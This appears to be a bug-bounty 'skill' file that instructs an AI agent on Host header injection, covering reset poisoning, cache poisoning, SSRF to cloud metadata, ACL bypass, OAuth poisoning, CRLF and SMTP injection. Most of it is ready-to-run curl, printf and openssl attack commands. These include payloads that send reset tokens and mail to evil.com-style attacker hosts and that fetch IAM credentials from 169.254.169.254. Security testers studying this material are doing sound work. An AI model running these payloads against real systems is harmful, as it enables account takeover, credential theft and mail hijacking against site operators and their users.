---
name: hunt-host-header
description: "Hunt Host Header Injection — password reset poisoning → ATO, web cache poisoning via unkeyed Host/X-Forwarded-Host, routing-based SSRF (Host picks upstream → cloud metadata/internal services), path-override SSRF/ACL-bypass (X-Original-URL/X-Rewrite-URL), OAuth redirect_uri/issuer poisoning, and absolute-URL link poisoning in emails. High to Critical when it reaches ATO or mass cache poisoning. Built on public Host-header research (PortSwigger 'Practical web cache poisoning' + James Kettle, and the classic password-reset-poisoning class). Use on any forgot-password flow, CDN/reverse-proxy-fronted app, OAuth/OIDC endpoint, or absolute-URL-in-email feature."
sources: portswigger_research, hackerone_public
report_count: 12
---

# HUNT-HOST-HEADER — Host Header Injection

## Grounding / Provenance

This skill is built from the public Host-header attack literature, not invented payloads.
Cite the *technique source* in your report, never a fabricated ID:

- **Password-reset poisoning class** — the canonical write-up is Skelet's/Detectify-era
  "Practical HTTP Host header attacks" (the Django `request.get_host()` → password-reset-link
  case). Many frameworks built the reset URL from the request Host with no `ALLOWED_HOSTS`-style
  allowlist. Cite the framework + the reflected-Host behaviour you actually observed.
- **Web cache poisoning via unkeyed Host / X-Forwarded-Host** — PortSwigger Research,
  James Kettle, "Practical Web Cache Poisoning" (2018) and "Web Cache Entanglement" (2020).
  These define unkeyed-input poisoning, which is the mechanism behind X-Forwarded-Host poisoning.
- **Routing-based SSRF** — PortSwigger Research, "Cracking the lens" / routing-based SSRF
  (Host header steers the front-end's upstream selection).

When you write the report, name the exact behaviour you reproduced (reflected header, cache HIT
on a fresh key, OOB hit from your Collaborator). Do **not** copy a CVE or H1 ID you have not
verified — a missing citation is always better than a wrong one.

---

## Crown Jewel Targets

Host header injection that reaches password reset links = Critical (ATO for any user).

**Highest-value chains:**
- **Password reset poisoning → ATO** — server builds the reset link from the request Host;
  attacker sets `Host: evil.com`; the victim's reset email points the token at the attacker →
  token captured on click → full ATO. Pre-account-takeover variant: even the victim *requesting*
  their own reset leaks the token to evil.com.
- **Web cache poisoning via unkeyed Host** — a CDN/reverse proxy caches a response that reflects
  an attacker `X-Forwarded-Host` into an absolute URL (script src, link, redirect) → poisoned
  entry served to every later visitor on that cache key → mass XSS/redirect/CSP bypass.
- **Routing-based SSRF** — the front-end uses the *Host header itself* to pick the upstream;
  `Host: 169.254.169.254` (or an internal hostname) makes it forward your request to that target
  → cloud metadata / internal admin panels.
- **Path-override SSRF / ACL bypass** — IIS/ASP.NET/Spring honour `X-Original-URL` /
  `X-Rewrite-URL` to override the routed path → reach `/admin` or internal endpoints the edge
  ACL thought it blocked. (Different layer from routing SSRF — see Phase 3.)
- **OAuth/OIDC poisoning** — Host drives `redirect_uri` or the OIDC `issuer` / discovery doc →
  auth-code or token theft → ATO.

---

## Attack Surface Signals

```
Any password reset / forgot-password / email-verification / invite endpoint
Any app behind CDN/reverse proxy (Cloudflare, Varnish, Fastly, Akamai, Nginx, HAProxy)
OAuth/OIDC authorization + /.well-known/openid-configuration endpoints
Absolute URLs constructed from request Host (set-password links, share links, webhooks)
Email-sending endpoints (transactional mail, notifications)
Reverse proxies that may route by Host (k8s ingress, service mesh, internal forward proxies)
```

**Dangerous header candidates (unkeyed / trusted inputs):**
```
Host                 X-Forwarded-Host      X-Host
X-Forwarded-Server   X-HTTP-Host-Override  Forwarded
X-Original-URL       X-Rewrite-URL         X-Override-URL   (path-override class)
```

---

## Step-by-Step Hunting Methodology

> Always test against **your own** registered test account. Never request another user's reset.

### Phase 1 — Password Reset Poisoning

```bash
# 1a. Override Host directly
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: evil.com" \
  -H "Content-Type: application/json" \
  -d '{"email":"your-test-account@target.com"}'

# 1b. X-Forwarded-Host (behind reverse proxy that trusts it)
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: $TARGET" \
  -H "X-Forwarded-Host: evil.com" \
  -d "email=your-test-account@target.com"

# 1c. Host + X-Forwarded-Host combo, and X-Host
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: $TARGET" -H "X-Host: evil.com" \
  -d "email=your-test-account@target.com"

# 1d. Dual-Host / Host override smuggling: some stacks read the SECOND Host
printf 'POST /forgot-password HTTP/1.1\r\nHost: %s\r\nHost: evil.com\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 33\r\nConnection: close\r\n\r\nemail=your-test-account@target.com' "$TARGET" \
  | openssl s_client -quiet -connect $TARGET:443 2>/dev/null

# 1e. Absolute-URL injection: keep real Host, append attacker host so the
#     reset link becomes https://TARGET.evil.com/... or routes the token out
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: $TARGET.evil.com" -d "email=your-test-account@target.com"

# 1f. Trailing-port / userinfo confusion (parsers that split on : or @)
curl -s -X POST https://$TARGET/forgot-password \
  -H "Host: $TARGET:1@evil.com" -d "email=your-test-account@target.com"
```

**Confirm:** open the reset email *in your own test inbox* and read the link host. The token must
appear under an attacker-controlled host (`evil.com`, `$TARGET.evil.com`, or a Collaborator
domain) for this to be a real finding. **Use a Burp Collaborator domain as the injected host** so
that when the victim clicks (or a preview-fetcher fetches), you capture the token out-of-band and
have proof — see Validation.

### Phase 2 — Web Cache Poisoning via Host / X-Forwarded-Host

Mechanism: this is a **reflection** bug, not an OOB bug. The injected host must be *reflected into
the response body* (an absolute URL, script `src`, `<link href>`, `<base href>`, redirect
`Location`, or canonical/og:url) **and** that response must be **cached on a key you do not
control**. No Collaborator callback is expected from the cache test itself — only later, if a
victim's browser loads the poisoned absolute URL.

```bash
# 2a. Is the host reflected into the body?
curl -s https://$TARGET/ \
  -H "Host: $TARGET" -H "X-Forwarded-Host: canary-$RANDOM.example" \
  | grep -i "canary"

# 2b. Is the response cacheable, and what is the cache key?
curl -sI "https://$TARGET/?cb=$RANDOM" \
  | grep -iE "cache-control|cf-cache-status|x-cache|age|via|surrogate|vary"
#   Look for: X-Cache/CF-Cache-Status: HIT, nonzero Age, Via: varnish/fastly/cloudfront.
#   Check Vary: — if Vary does NOT include X-Forwarded-Host, the header is UNKEYED → poisonable.

# 2c. Prove poisoning: poison once, then fetch CLEAN (no injected header) on same key.
URL="https://$TARGET/?cb=poison$RANDOM"
curl -s "$URL" -H "X-Forwarded-Host: evilcdn.example" >/dev/null   # poison
curl -s "$URL" | grep -i "evilcdn.example"                        # clean victim view → reflected = POISONED
```

**False-positive killers (mandatory):**
- A reflection that only ever appears for *your* request (because the header is **keyed**, e.g. in
  `Vary`, or the CDN includes Host in the key) is **not** poisoning — confirm 2c returns the
  payload on a request that *omits* the header.
- `Age: 0` + `MISS` every time → no shared cache → no mass impact. Demote to self-only / Low.
- Confirm blast radius from a **second machine / fresh egress IP / incognito** before claiming
  "mass". Cache scope is often per-edge / per-cookie / per-geo.

### Phase 3 — SSRF via Host Header — TWO DISTINCT MECHANISMS (do not conflate)

These operate at different layers. Test them separately; they do **not** compose into one request.

**(3A) Routing-based SSRF — the Host header selects the upstream.** The path goes on the
**request line**, exactly as a normal request, because the metadata service / internal host serves
plain HTTP and only sees the request line + headers you forward. `X-Original-URL` is irrelevant
here — the EC2 IMDS ignores it.

```bash
# Correct routing-SSRF probe: path on the request line, Host steers the proxy upstream.
curl -s "https://$TARGET/latest/meta-data/" -H "Host: 169.254.169.254"
curl -s "https://$TARGET/latest/meta-data/iam/security-credentials/" -H "Host: 169.254.169.254"

# GCP / Azure equivalents (still routing via Host):
curl -s "https://$TARGET/computeMetadata/v1/" \
  -H "Host: metadata.google.internal" -H "Metadata-Flavor: Google"
curl -s "https://$TARGET/metadata/instance?api-version=2021-02-01" \
  -H "Host: 169.254.169.254" -H "Metadata: true"

# Internal hostname / port routing:
curl -s "https://$TARGET/" -H "Host: localhost:6379"   # Redis behind the proxy
curl -s "https://$TARGET/" -H "Host: internal-admin.svc.cluster.local"

# Blind / no reflection? Point the Host at a Collaborator subdomain and watch for the
# proxy's outbound DNS/HTTP lookup — that proves the front-end resolves the attacker host.
curl -s "https://$TARGET/" -H "Host: $COLLAB"
```

**(3B) Path-override SSRF / ACL bypass — `X-Original-URL` / `X-Rewrite-URL`.** This is an
IIS/ASP.NET/Spring-Cloud-Gateway feature where the app overrides the *routed path*. The real Host
stays put; you are bypassing an **edge path ACL**, not steering an upstream. Keep the real Host.

```bash
# Reach an internal/blocked path the edge thought it denied. Real Host stays.
curl -s "https://$TARGET/" -H "Host: $TARGET" -H "X-Original-URL: /admin"
curl -s "https://$TARGET/" -H "Host: $TARGET" -H "X-Rewrite-URL: /internal/metrics"
# Diff against a direct GET /admin (which the edge blocks) — a different status/body proves override.
```

> The old probe `Host: 169.254.169.254` + `X-Original-URL: /latest/meta-data/` was wrong: those
> two headers act at different layers and never compose. Use 3A for metadata, 3B for ACL bypass.

### Phase 4 — OAuth / OIDC / SAML Poisoning

```bash
# Does the authorization endpoint build redirect_uri / display URL from Host?
curl -s "https://$TARGET/oauth/authorize?response_type=code&client_id=app&redirect_uri=https://$TARGET/cb" \
  -H "Host: evil.com" | grep -iE "redirect|location|action="

# OIDC discovery: if issuer/endpoints reflect Host, the whole flow can be re-pointed.
curl -s "https://$TARGET/.well-known/openid-configuration" -H "X-Forwarded-Host: evil.com" \
  | grep -iE "issuer|authorization_endpoint|token_endpoint|jwks_uri"
```

**Confirm:** the auth code / token must actually be delivered to the attacker host (capture on
Collaborator) — a reflected string alone is not ATO.

### Phase 5 — Header Fuzzing (Param Miner)

Burp **Param Miner → Guess headers** is faster and finds unkeyed/cache-affecting headers the list
below misses. Manual sweep:

```bash
HOST_HEADERS=(X-Forwarded-Host X-Host X-Forwarded-Server X-HTTP-Host-Override \
  Forwarded X-Original-URL X-Rewrite-URL X-Override-URL X-Forwarded-Scheme)
for H in "${HOST_HEADERS[@]}"; do
  echo "=== $H ==="
  curl -s -I "https://$TARGET/" -H "$H: canary-$RANDOM.example" \
    | grep -iE "location|x-cache|cf-cache|age|set-cookie"
done
```

---

## Chain Table

| Finding | Chain to | Impact |
|---------|----------|--------|
| Reset link host = attacker (own test acct) | Collaborator-host injection → capture token on click | Critical — ATO any user |
| X-Forwarded-Host reflected in absolute URL + cacheable, unkeyed | Poison key → clean fetch returns payload → load XSS/redirect | High — mass cache poisoning |
| Front-end routes by Host | `Host: 169.254.169.254` path-on-request-line → creds | High/Critical — SSRF → cloud creds |
| `X-Original-URL` overrides path | Reach `/admin` blocked at edge | High — ACL bypass / SSRF |
| OAuth redirect_uri/issuer built from Host | Re-point flow → capture code/token on Collaborator | Critical — ATO via code theft |

---

## Validation (house discipline)

✅ **Password reset:** the token URL in **your own test account's email** uses an
attacker-controlled host. Strongest proof = inject a **Collaborator** host and show the inbound
HTTP hit carrying the token when the link is clicked/previewed (OOB capture).
✅ **Cache poison:** a request that **omits** the injected header (fresh egress IP / incognito)
still returns the attacker payload → shared-cache poisoning proven. Demote to Low if Vary-keyed or
`MISS`/`Age:0` only.
✅ **Routing SSRF:** real response body from `169.254.169.254` / internal host, **or** an OOB
DNS/HTTP hit on your Collaborator from the front-end (blind case).
✅ **Path-override:** status/body diff vs the edge-blocked direct request proves the override took.
✅ **OAuth/OIDC:** the auth code / token is actually delivered to the attacker host (captured),
not merely reflected.

**Always rule out false positives:**
- Reflected ≠ cached. Cached-for-you ≠ cached-for-others (check `Vary`, second IP).
- A 200 echoing your Host string is not SSRF unless the *response content* came from the internal
  target or your Collaborator fired.
- Some mailers rewrite links to a fixed `SITE_URL` regardless of Host — reflected header in the
  HTTP response does not guarantee a poisoned *email*; verify the email body.

**Severity:**
- Reset → ATO for any user: Critical
- Routing SSRF → cloud metadata creds: Critical (if creds usable) / High
- Cache poisoning → mass XSS/redirect (shared key proven): High
- Path-override → internal/admin reach: High
- Reflected only, uncacheable, not in email, no internal reach: Low / informational

## PortSwigger gap-fill (2026-09-05)
Additional Host-header attacks: **virtual-host brute-forcing** — enumerate internal apps by sending
different `Host:` values to the same IP (internal/staging vhosts not in public DNS). **Connection-
state attack** — front-end routes only the FIRST request on a keep-alive connection by Host; smuggle
a second request to an internal vhost on the same connection (first-request routing / connection
reuse). **Validation bypasses** — duplicate `Host` headers, absolute-URL request line
(`GET https://target/ …` + injected Host), indented/space-prefixed header, `X-Forwarded-Host`/`X-Host`.

## Techniques From Disclosed Paid Reports (HackerOne)

The disclosed corpus for this class is dominated by **CRLF / newline injection into the Host
(and other request-derived header values)** — a layer the sections above only brush. Add these:

### CRLF injection *inside* the Host header value → response splitting / Set-Cookie / request smuggling
Distinct from the "duplicate/absolute-URL Host" validation bypasses above: here the **value of
`Host` (or `X-Forwarded-Host`) carries an encoded CRLF** that the HTTP client/lib fails to reject,
so the newline is emitted on the wire and splits headers or injects a whole second request.
- **Node.js `undici` fetch/`undici.request`** accepted `\r\n` in the `host` option → HTTP header
  injection / response splitting; undici ≤5.14.0 (16.x/18.x/19.x). An attacker controlling the
  Host value injects arbitrary headers. Refs: https://hackerone.com/reports/1878489 ($600),
  https://hackerone.com/reports/1820955
- **CRLF in `Content-Type` (undici ≤5.8.1, CVE-2022-35948)** let the attacker inject an *entire
  extra HTTP request* into one `request()` call — client-side request smuggling. Treat any
  attacker-influenced header value (Host, CT, custom) as a smuggling vector when the HTTP lib does
  no newline validation. Ref: https://hackerone.com/reports/1664019
- **Classic response-splitting → arbitrary `Set-Cookie`:** inject `%0d%0a` so the server emits a
  cookie you chose (session fixation primitive). Ref: https://hackerone.com/reports/237357
```bash
# Probe: encoded CR/LF in Host and X-Forwarded-Host values — look for an injected header reflected on the wire.
curl -s -i "https://$TARGET/" -H $'Host: '"$TARGET"$'\r\nX-Injected: crlf1'   # raw CRLF via $'...'
# URL-encoded forms the target lib may decode before using the value:
#   evil.com%0d%0aSet-Cookie:%20pwned=1       evil.com%0d%0aX-Injected:%20crlf
#   also try %0D%0A, %0a, %23%0a,  /  (line/para sep), and bare \n
printf 'GET / HTTP/1.1\r\nHost: %s\r\nX-Forwarded-Host: a.com\r\nSet-Cookie: p=1\r\n\r\n' "$TARGET" | openssl s_client -quiet -connect $TARGET:443 2>/dev/null
```
**Detect:** your injected header/`Set-Cookie`/second-request appears in the response. For blind
smuggling, point the injected second request's Host at a Collaborator and watch for the hit.

### Newline → SMTP command injection in email-generating fields (reset/invite/calendar mail)
The skill lists "email-sending endpoints" as surface but not this exploit: a field that flows into
the SMTP transaction (recipient, `ORGANIZER`, display name, subject) with **unvalidated newlines**
lets you inject SMTP verbs and **hijack the already-authenticated SMTP session** — add recipients,
rewrite `MAIL FROM`, send mail as the app.
- **Nextcloud appointment booking** — newlines in the booking `email` field injected SMTP commands.
  Ref: https://hackerone.com/reports/1509216
- **Nextcloud Mail iCalendar** — newlines in the `ORGANIZER` property of a poisoned `.ics`.
  Ref: https://hackerone.com/reports/1516377
```bash
# Inject a CRLF + SMTP verb into any mail-bound field (impact depends on backend MTA):
#   victim@t.com%0d%0aRCPT TO:<attacker@evil.com>
#   victim@t.com%0d%0aMAIL FROM:<ceo@t.com>%0d%0aDATA%0d%0a...
```
**Detect:** the extra RCPT/mail actually delivers, or the MTA logs/response shows the injected verb.

### Newline in a config/credential field → RCE or internal-service protocol smuggling
When an **admin-settable** value (SMTP server config, LDAP bind password) takes newlines, it can
cross from "config string" into command/protocol territory:
- **Grafana SMTP param injection → RCE** ($5000): newlines in the SMTP server/password config
  bled into the image-renderer `rendering_args` → code execution.
  Ref: https://hackerone.com/reports/1200647
- **Owncloud `user_ldap` password field → protocol smuggling** (gopher-style): newlines let an
  admin speak plaintext protocols (SMTP, Redis) to internal services → arbitrary mail / RCE.
  Pairs with Phase 3 routing-SSRF as a *second* way to reach internal services.
  Ref: https://hackerone.com/reports/1054282

### CRLF via a reflected request param → HTTP response-header injection (OAuth/redirect flows)
Companion to Phase 4: a parameter (not the Host) reflected into a response header splits it.
- **Mozilla Bugzilla `/oauth/authorize` `redirect_uri`** — CRLF injected arbitrary response
  headers → session manipulation / open redirect ($200). Ref: https://hackerone.com/reports/2147132
- **Reflected CRLF → XSS** (`file_name` param, PangleGlobal). Ref: https://hackerone.com/reports/2189960
Fuzz `redirect_uri`, `next`, `returnUrl`, `file_name` with `%0d%0a<header>:` and `%0d%0a%0d%0a<html>`.

### Control-character filter bypass: leading/trailing whitespace
Filters that reject control chars **in the middle** of a value often miss **leading/trailing**
control/whitespace chars — use that to smuggle an otherwise-blocked newline past validation.
Ref (Nextcloud): https://hackerone.com/reports/1402249. Also applies to log forging when untrusted
input is logged before validation (Monero ZMQ RPC): https://hackerone.com/reports/3621606

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### $10k Host Header (2016)
- **What:** $10,000 bounty from host header injection leading to password reset poisoning on a major target
- **When to use:** any password reset flow — always test `Host`, `X-Forwarded-Host`, `X-Host`, `X-Original-Host`
- **Key insight:** even when the app ignores `X-Forwarded-Host`, try double `Host` headers, `Host: target.com\r\nHost: evil.com`, and `Host: evil.com` with `X-Forwarded-For` to confuse the backend into using the second Host for link generation while the load balancer routes on the first
- URL: https://www.ezequiel.tech/p/10k-host-header.html

### Scratching the Surface of Host Headers in Safari (2018)
- **What:** Safari-specific host header parsing quirks that bypass server-side validation
- **When to use:** when testing targets where Safari users are in scope — Safari handles authority differently
- **Key insight:** Safari normalizes certain characters in the Host header differently than Chrome/Firefox — `Host: target.com%00.evil.com` or `Host: target.com\@evil.com` may be interpreted differently by Safari vs the backend
- URL: https://labs.detectify.com/2018/04/04/host-headers-safari/

### Practical HTTP Host Header Attacks (2013)
- **What:** Comprehensive reference on host header attack patterns — password reset, cache poisoning, web-cache deception
- **When to use:** foundational reference for any host header testing engagement
- **Key insight:** host header attacks go beyond password reset — cache poisoning via Host (poison cached page with attacker's host → JS loaded from attacker CDN), virtual-host routing confusion (access internal admin vhost), and server-side request routing manipulation
- URL: https://www.skeletonscribe.net/2013/05/practical-http-host-header-attacks.html
